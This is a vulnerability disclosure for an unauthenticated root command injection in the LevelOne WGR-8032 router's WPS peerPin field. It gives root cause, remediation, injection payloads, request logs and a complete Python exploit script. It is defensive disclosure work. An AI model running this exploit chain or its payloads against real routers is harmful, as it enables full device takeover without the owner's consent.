# LevelOne WGR-8032 — WPS peerPin root command injection (CAN-2026-2043760)

**MITRE CAN:** CAN-2026-2043760
**Evidence date:** 2026-12-12 (mirror)  
**Status:** CVE ID requested via MITRE CNA-LR; this page is the durable evidence mirror for the original report referenced in the request.  
**Contact:** waterhunter2000@gmail.com

---

## Finding writeup

```
# FINDING: LevelOne WGR-8032 — unauthenticated root command injection via WPS peer PIN (`/boafrm/formWsc` peerPin)

- **Status**: runtime-verified on emulated vendor firmware (no physical unit required)
- **CWE**: CWE-78 (OS Command Injection)
- **CVSS 3.1**: `AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **8.8 (High)**
  (LAN-side attacker against the web UI. If the web UI is exposed to WAN, change AV:A → AV:N = 9.8.)
- **Vendor**: LevelOne (WGR-8032 300 Mbps Wireless Router)
- **Affected image**: `wgr8032.bin`, 6,890,532 bytes, sha256 `ea9a18ac8dcdc9963bcc6ecfa3d3f4d829afa051737ef299a0e14ab4c7702b17`
  (rootfs SquashFS dated 2018-05-17; vendor web UI `LevelOne WGR-8032`)
- **Vulnerable binary (unmodified)**: `bin/boa`, md5 `f7a296ad894a30e7711a7b941ead57e7`,
  sha256 `f742579cd28c2d1d704b8a5b9cd93465bb00372adab8bbd9bb75dacf1d2b4d81`
- **Vendor notification**: 2026-11-17, Gmail u/1 (waterhunter2000@gmail.com) → `info@level-one.com`, `support@cptech.com`
  (historic `level1tech.com` no longer resolves; delivered, no bounce as of 2026-11-17)
- **Proof page**: https://github.com/waterhunter2000-svg/vulnerability-reports/issues/14
- **CVE request**: MITRE CNA-LR **CAN-2026-2043760** (submitted 2026-11-17, portal "successfully created")

## 1. Summary

The WGR-8032 web server (`boa 0.94.14rc21`, Realtek SDK build) exposes the WPS configuration
form handler `/boafrm/formWsc` without authentication. The form parameter `peerPin` is inserted
verbatim into a shell command:

```c
sprintf(cmd, "echo %s > /var/wps_peer_pin", peerPin);   /* FUN_0043b1a8 @ 0x43b1a8 */
system(cmd);                                             /* boa runs as root (boa.conf: User root) */
```

An attacker who can reach the web server can therefore execute arbitrary commands as `root`.
The only request-level precondition is a 30-second "page visit" session token that the server
issues to **any** client that fetches a page containing the form (e.g. `GET /wlwps.html`);
no credentials are involved. The WPS branch additionally requires MIB `0x10e` (WPS enabled)
to be non-zero; the same handler sets this flag through the legitimate request
`resetUnCfg=1&disableWPS=ON`, so the whole chain is reachable remotely over HTTP.

## 2. Root cause

Decompiled handler (`bin/boa`, MIPS32 BE, address `0x43b1a8`):

```c
/* ... setPIN/peerPin must both be non-empty ... */
apmib_get(0x10e, &local_210);
if (local_210 == 0) {
    /* digit filter, iwpriv set_mib pin=<digits> */
    sprintf(buf, "iwpriv %s set_mib pin=%s", ifname, digits);
    system(buf);
} else {
    local_210 = 0;
    apmib_set(0x10e, &local_210);      /* clear flag */
    FUN_00438158();
    sprintf(buf, "echo %s > /var/wps_peer_pin", peerPin);  /* <- sink, no quoting/filtering */
    system(buf);
    FUN_00437b74("bridge");
}
```

`peerPin` comes directly from the HTTP body (`FUN_0040eb54(req,"peerPin","")`); the digit
filter is only applied in the *other* (WPS-disabled) branch, so any metacharacters survive.

## 3. Attack chain (verified)

`boa` serves the UI on TCP/80, runs as root, and dispatches `/boafrm/*` only for clients
that have fetched a page referencing the form within the last 30 s (client IP+MAC hash).
The chain:

1. `GET /wlwps.html` → 200, registers `formWsc` for the client for 30 s (no credentials).
2. `POST /boafrm/formWsc` body `resetUnCfg=1&disableWPS=ON&submit-url=/wlwps.html`
   → handler takes the `resetUnCfg` branch, sets MIB `0x10e = 1`, returns `302 /countDownPage.htm`.
3. `GET /wlwps.html` again (new 30 s window).
4. `POST /boafrm/formWsc` body
   `setPIN=12345678&peerPin=12345678%3Bid%3E%2Fvar%2Ftmp%2Fpwn_l1%3Becho%20x&submit-url=/wlwps.html`
   → handler sees `0x10e != 0`, executes
   `echo 12345678;id>/var/tmp/pwn_l1;echo x > /var/wps_peer_pin` as root.

Observed marker file on the emulated device:

```
/var/tmp/pwn_l1:
uid=0(root) gid=0(root) groups=0(root)
```

A second payload using command substitution — `peerPin=12345678$(id>/var/tmp/pwn_cmd)` —
also executed (marker identical), i.e. no filtering of `;`, `$()`, backticks or whitespace.

### Three-state differential (control / positive / negative)

| State | Requests | Result |
|---|---|---|
| Control (gate + legitimate PIN) | GET, gate POST, GET, `setPIN=12345678&peerPin=12345678` | `HTTP 200`, `/var/wps_peer_pin` = `12345678` (normal WPS behaviour) |
| Positive (gate + injection) | GET, gate POST, GET, `setPIN=12345678&peerPin=12345678;id>/var/tmp/pwn_l1;echo x` | `HTTP 200`, marker `uid=0(root)`, `/var/wps_peer_pin` = `x` |
| Negative (no gate + injection) | GET, `setPIN=12345678&peerPin=12345678;id>/var/tmp/pwn_neg;echo neg` | `HTTP 200`, **no marker**, `/var/wps_peer_pin` unchanged → the vulnerable branch is reached only when MIB `0x10e != 0` |

This confirms the sink and the gate semantics rather than a harness artefact.

## 4. Emulation harness (why the evidence is trustworthy)

`bin/boa` was executed **unmodified** (md5 identical to the firmware image). The rootfs was
run under `qemu-mips-static` (big-endian MIPS user-mode) inside an x86_64 container with the
firmware's own `/bin/sh` replaced by an x86_64 busybox so that `system()` can execute.

The only patch is in the vendor `lib/libapmib.so`, and it does **not** touch the vulnerable
code path: the real `apmib_init()` needs the router's flash (`/dev/mtdblock0`) and fails under
emulation, leaving `pMib/pHwSetting` NULL. The harness replaces only `apmib_init()` with a
shm-backed, zero-initialised MIB store (plus no-op stubs for flash-write helpers), so that the
existing `apmib_get/apmib_set` implementation and the WPS form logic run as on the device.
In particular, the gate is set through the legitimate `resetUnCfg` request — no MIB value is
pre-seeded and no branch in `boa` is patched.

Details, byte offsets, patched-library sha256 and the three-state log:
`evidence_20261117.txt`, `../lab/harness/`.

## 5. Impact

- Arbitrary command execution as **root** on the router (full device compromise).
- Reachable without credentials from the LAN (default), or from WAN if remote management /
  port-forwarding exposes the web UI. Only a 30 s page-visit token is needed; it is issued to
  any client.
- Persistence, traffic interception, credential theft, botnet recruitment.

## 6. Dedup (2026-11-17)

- NVD keyword `wgr-8032`: **0 results**.
- NVD keyword `LevelOne WGR`: **0 results**.
- NVD keyword `wps_peer_pin`: **0 results**.
- LevelOne has 14 NVD entries for **other** models (WBR-3460/6013/6012 etc.); none covers
  WGR-8032 or this sink.
- Same Realtek SDK WPS pattern was reported by us for Netis WF2409E/WF2419E
  (MITRE CAN-2026-2043698) — different vendor/model, not a duplicate.

## 7. Remediation

1. Validate `peerPin` server-side with a strict allowlist (`^[0-9]{4,8}$`) before any use.
2. Never build shell commands from request data: replace `system("echo %s > ...")` with a
   direct file write (or an `execve` argument array); same for the `iwpriv` call.
3. Require authentication on all `/boafrm/*` handlers; the 30 s page-visit token is not a
   security control.
4. Restrict the web UI to the LAN and remove remote-management exposure.

## 8. Disclosure timeline

- 2026-11-17: runtime verification completed (emulation, vendor firmware, unmodified `boa`).
- 2026-11-17: vendor notification sent (Gmail u/1 → info@level-one.com, support@cptech.com).
- 2026-11-17: public proof page published (GitHub issue 14) and MITRE CAN-2026-2043760 submitted.
- 90-day disclosure window: **2027-02-15** (or earlier if a fix ships).
```

## Runtime PoC evidence

```
LevelOne WGR-8032 — WPS peerPin command injection — runtime evidence
=====================================================================
Date: 2026-11-17
Researcher: waterhunter2000 (waterhunter2000@gmail.com)
Target image: wgr8032.bin (vendor firmware image, 6,890,532 bytes)
  md5    4c7c1ac449efc6448aeb5de7ce55ea01
  sha256 ea9a18ac8dcdc9963bcc6ecfa3d3f4d829afa051737ef299a0e14ab4c7702b17
Rootfs: SquashFS v4 LE, build timestamp 2018-05-17 (unblob extraction)
Web server binary: bin/boa
  md5    f7a296ad894a30e7711a7b941ead57e7   <- identical in firmware and in the running lab
  sha256 f742579cd28c2d1d704b8a5b9cd93465bb00372adab8bbd9bb75dacf1d2b4d81
  type   ELF 32-bit MSB MIPS32 rel2, dynamically linked (uClibc)

A. Emulation harness (no changes to boa)
---------------------------------------
- Guest: vendor rootfs chroot under qemu-mips-static (big-endian MIPS user-mode) inside an
  x86_64 Debian container; /bin/sh replaced by an x86_64 busybox so system() can execute
  host-native commands (same technique used for the Netis WF2409E/WF2419E WPS finding).
- boa runs from /etc/boa with the shipped boa.conf (Port 80, User root, DocumentRoot /web).
- Vendor flash is absent, so the unmodified vendor libapmib.so cannot initialise its MIB
  pointers and boa would abort before serving (NULL pMib). The harness patches ONLY
  lib/libapmib.so:
    * apmib_init() replaced (file offset 0x801c) with: shmget(IPC_PRIVATE, 0x40000,
      IPC_CREAT|0666) + shmat, store the mapping into the library's PTR_pMib /
      PTR_pMibDef / PTR_pHwSetting globals, return 1. This gives the vendor's own
      apmib_get()/apmib_set() a valid zeroed MIB area.
    * no-op stubs (li v0,1; jr ra; nop) at file offsets:
        0x392c save_cs_to_file
        0x4458 apmib_updateFlash
        0x4da0 apmib_updateDef
        0x5038 apmib_update
        0x9198 apmib_reinit
        0x731c apmib_init_HW
        0x4b64 apmib_sem_lock
        0x4ac8 apmib_sem_unlock
  No branch, string, table or handler in boa is modified; no MIB value is pre-seeded.
  The WPS enable flag (MIB 0x10e) is set exclusively through the legitimate resetUnCfg
  request handled by the firmware itself.
- Vendor libapmib.so hashes:
    original  sha256 aaf6fba22b8d200127f7815b98f0da2f46e39b57578ccf0351911c66d64c71db
    patched   sha256 744bf934915b9f4a82259301421c6ee860ae75612094e2918be02bc68af04be2
- Reproducible patch recipe: ../lab/harness/ (patch_init.S + build_patched_libapmib.py)

B. Server startup
-----------------
  # chroot /l1lab /qemu-mips-static /bin/boa
  boa: server version Boa/0.94.14rc21
  boa: server built May 17 2018 at 13:52:51.
  boa: starting server pid=..., port 80
  GET / -> HTTP/1.0 200 OK, Server: Boa/0.94.14rc21, title "LevelOne WGR-8032"

C. Request-level gate (needed before form handlers are dispatched)
------------------------------------------------------------------
boa only dispatches /boafrm/<name> for clients that fetched a page containing the form
within 30 s (alias/asp session table keyed by client IP+MAC hash). Fetching
GET /wlwps.html (which contains action=/boafrm/formWsc) satisfies the gate for the
same client. No credentials/cookies are involved.

D. Control: legitimate WPS PIN (gate + normal peerPin)
------------------------------------------------------
1) GET /wlwps.html
   HTTP/1.0 200 OK   (23 KB page)

2) POST /boafrm/formWsc HTTP/1.0
   Host: 127.0.0.1
   Referer: http://127.0.0.1/wlwps.html
   Content-Type: application/x-www-form-urlencoded
   Content-Length: 44

   resetUnCfg=1&disableWPS=ON&submit-url=/wlwps.html
   ->
   HTTP/1.0 302 Redirect
   Location: http://127.0.0.1/countDownPage.htm

3) GET /wlwps.html
   HTTP/1.0 200 OK

4) POST /boafrm/formWsc HTTP/1.0
   Content-Length: 56

   setPIN=12345678&peerPin=12345678&submit-url=/wlwps.html
   ->
   HTTP/1.0 200 OK

   /var/wps_peer_pin: 12345678      (expected device behaviour)

E. Positive: injection through peerPin (gate + metacharacters)
-------------------------------------------------------------
1) GET /wlwps.html
2) POST /boafrm/formWsc   resetUnCfg=1&disableWPS=ON&submit-url=/wlwps.html
   -> HTTP/1.0 302 Redirect Location: http://127.0.0.1/countDownPage.htm
3) GET /wlwps.html       (fresh 30 s window)
4) POST /boafrm/formWsc HTTP/1.0
   Content-Length: 99

   setPIN=12345678&peerPin=12345678%3Bid%3E%2Fvar%2Ftmp%2Fpwn_l1%3Becho%20x&submit-url=/wlwps.html
   (decoded peerPin: 12345678;id>/var/tmp/pwn_l1;echo x)
   ->
   HTTP/1.0 200 OK

   /var/tmp/pwn_l1:
     uid=0(root) gid=0(root) groups=0(root)

   /var/wps_peer_pin:
     x                      (last command of the injected sequence)

   Server log while serving the injected request: no errors; pid stayed alive.

F. Positive variant: command substitution
-----------------------------------------
After re-arming the gate:
   peerPin = 12345678%24%28id%3E%2Fvar%2Ftmp%2Fpwn_cmd%29
   (decoded: 12345678$(id>/var/tmp/pwn_cmd))
   -> HTTP/1.0 200 OK
   /var/tmp/pwn_cmd:
     uid=0(root) gid=0(root) groups=0(root)
   /var/wps_peer_pin:
     12345678               (command substitution produced no stdout)

G. Negative control: same injection without enabling the WPS gate
----------------------------------------------------------------
MIB 0x10e was left at 0 (fresh server state; the vulnerable branch had also reset it).
1) GET /wlwps.html
2) POST /boafrm/formWsc
   setPIN=12345678&peerPin=12345678%3Bid%3E%2Fvar%2Ftmp%2Fpwn_neg%3Becho%20neg&submit-url=/wlwps.html
   -> HTTP/1.0 200 OK
   /var/tmp/pwn_neg: does not exist          <- payload not executed
   /var/wps_peer_pin: unchanged ("x")
   The handler instead took the WPS-disabled branch (digit filter -> iwpriv), as
   decompilation predicts. This proves the gate is real and the positive results are
   not a harness artifact.

H. Decompilation anchors (firmware bin/boa, base 0x400000)
----------------------------------------------------------
- Handler: FUN_0043b1a8 @ 0x43b1a8 (WPS form /boafrm/formWsc)
    peerPin  = FUN_0040eb54(req,"peerPin","")
    apmib_get(0x10e,&v); if (v) {
        v=0; apmib_set(0x10e,&v);
        sprintf(buf,"echo %s > /var/wps_peer_pin", peerPin);
        system(buf);
    } else { digit filter; sprintf("iwpriv %s set_mib pin=%s",...); system(); }
- Gate setter in the same handler: resetUnCfg == '1' -> disableWPS=="ON" ->
    apmib_set(0x10e,&one) and 302 /countDownPage.htm
- Form dispatch / session check: FUN_0040edac (30 s, 4 slots, hash of client IP+MAC),
  populated when a rendered page contains "boafrm/<name>" (FUN_00406090).
- boa runs as root: /etc/boa/boa.conf -> User root / Group root.

I. Dedup (2026-11-17, NVD API 2.0)
---------------------------------
keywordSearch=wgr-8032      -> totalResults 0
keywordSearch=LevelOne WGR  -> totalResults 0
keywordSearch=wps_peer_pin  -> totalResults 0
LevelOne's existing NVD entries cover other models only (WBR-3460/6013/6012).
Related but distinct: our Netis WF2409E/WF2419E WPS pin_host finding (CAN-2026-2043698).

J. Note on exposure
-------------------
The chain needs HTTP access to the router's web server. Default is LAN-side.
If remote management or a port-forward exposes TCP/80, the same chain works from WAN
(CVSS AV:N -> 9.8).
```

## PoC script

```
#!/usr/bin/env python3
"""LevelOne WGR-8032 WPS peerPin command injection - HTTP PoC.

Chain (no credentials):
  1. GET <page>                 -> registers /boafrm/formWsc for this client (30 s)
  2. POST /boafrm/formWsc       resetUnCfg=1&disableWPS=ON  -> MIB 0x10e = 1
  3. GET <page>                 -> fresh 30 s window
  4. POST /boafrm/formWsc       setPIN=12345678&peerPin=<payload>
     -> boa executes: echo <payload> > /var/wps_peer_pin   (system(), root)

Default payload writes /var/tmp/pwn_l1 on the device:
  12345678;id>/var/tmp/pwn_l1;echo x

Verification is out-of-band (device console / local emulator):
  cat /var/tmp/pwn_l1
For the emulation lab used in the report:
  docker exec <container> cat /l1lab/var/tmp/pwn_l1

Safety: only loopback/private targets are allowed by default. A non-private
target requires --authorized (you confirm you own it or have written permission).
"""
import argparse
import http.client
import ipaddress
import socket
import sys
import time
from urllib.parse import quote, urlsplit

DEFAULT_TARGET = "http://127.0.0.1"
DEFAULT_PAGE = "/wlwps.html"
GATE_BODY = "resetUnCfg=1&disableWPS=ON&submit-url=" + DEFAULT_PAGE
DEFAULT_PAYLOAD = "12345678;id>/var/tmp/pwn_l1;echo x"


def host_is_private(host: str) -> bool:
    if host in ("localhost", ""):
        return True
    try:
        infos = socket.getaddrinfo(host, None)
    except socket.gaierror:
        return False
    for info in infos:
        ip = ipaddress.ip_address(info[4][0])
        if not (ip.is_loopback or ip.is_private or ip.is_link_local):
            return False
    return True


def request(base: urlsplit, method: str, path: str, body: str | None = None,
            referer: str | None = None, timeout: float = 20.0):
    cls = http.client.HTTPSConnection if base.scheme == "https" else http.client.HTTPConnection
    conn = cls(base.hostname, base.port, timeout=timeout)
    headers = {"Host": base.netloc}
    if referer:
        headers["Referer"] = referer
    payload = None
    if body is not None:
        payload = body.encode()
        headers["Content-Type"] = "application/x-www-form-urlencoded"
        headers["Content-Length"] = str(len(payload))
    conn.request(method, path, body=payload, headers=headers)
    resp = conn.getresponse()
    data = resp.read(4096)
    conn.close()
    return resp.status, resp.getheader("Location"), data


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--target", default=DEFAULT_TARGET, help="base URL (default %(default)s)")
    ap.add_argument("--page", default=DEFAULT_PAGE, help="page containing the form")
    ap.add_argument("--payload", default=DEFAULT_PAYLOAD,
                    help="peerPin value / shell command (default writes /var/tmp/pwn_l1)")
    ap.add_argument("--authorized", action="store_true",
                    help="confirm authorization for a non-private target")
    ap.add_argument("--delay", type=float, default=0.5, help="pause between steps")
    args = ap.parse_args()

    base = urlsplit(args.target)
    if not base.hostname:
        print("[-] bad target", file=sys.stderr)
        return 2
    if not host_is_private(base.hostname) and not args.authorized:
        print("[-] target is not loopback/private; rerun with --authorized only if you have "
              "written permission to test it.", file=sys.stderr)
        return 2

    ref = f"{base.scheme}://{base.netloc}{args.page}"
    print("[*] target:", args.target, "page:", args.page)
    print("[*] payload:", args.payload)

    st, _, _ = request(base, "GET", args.page)
    print("[1] GET page          ->", st)
    time.sleep(args.delay)

    st, loc, _ = request(base, "POST", "/boafrm/formWsc", GATE_BODY, referer=ref)
    print("[2] POST gate         ->", st, loc or "")
    time.sleep(args.delay)

    st, _, _ = request(base, "GET", args.page)
    print("[3] GET page          ->", st)
    time.sleep(args.delay)

    body = "setPIN=12345678&peerPin=" + quote(args.payload, safe="") + "&submit-url=" + args.page
    st, loc, data = request(base, "POST", "/boafrm/formWsc", body, referer=ref)
    print("[4] POST payload      ->", st, loc or "")
    head = data.split(b"\r\n\r\n", 1)[-1][:200]
    if head:
        print("    body:", head.decode("latin-1", "replace").replace("\n", " "))

    print("[*] verify on the device: cat /var/tmp/pwn_l1  (expect uid=0(root) ...)")
    print("[*] note: step 4 returns 200/302; the command runs blind on the device.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
```
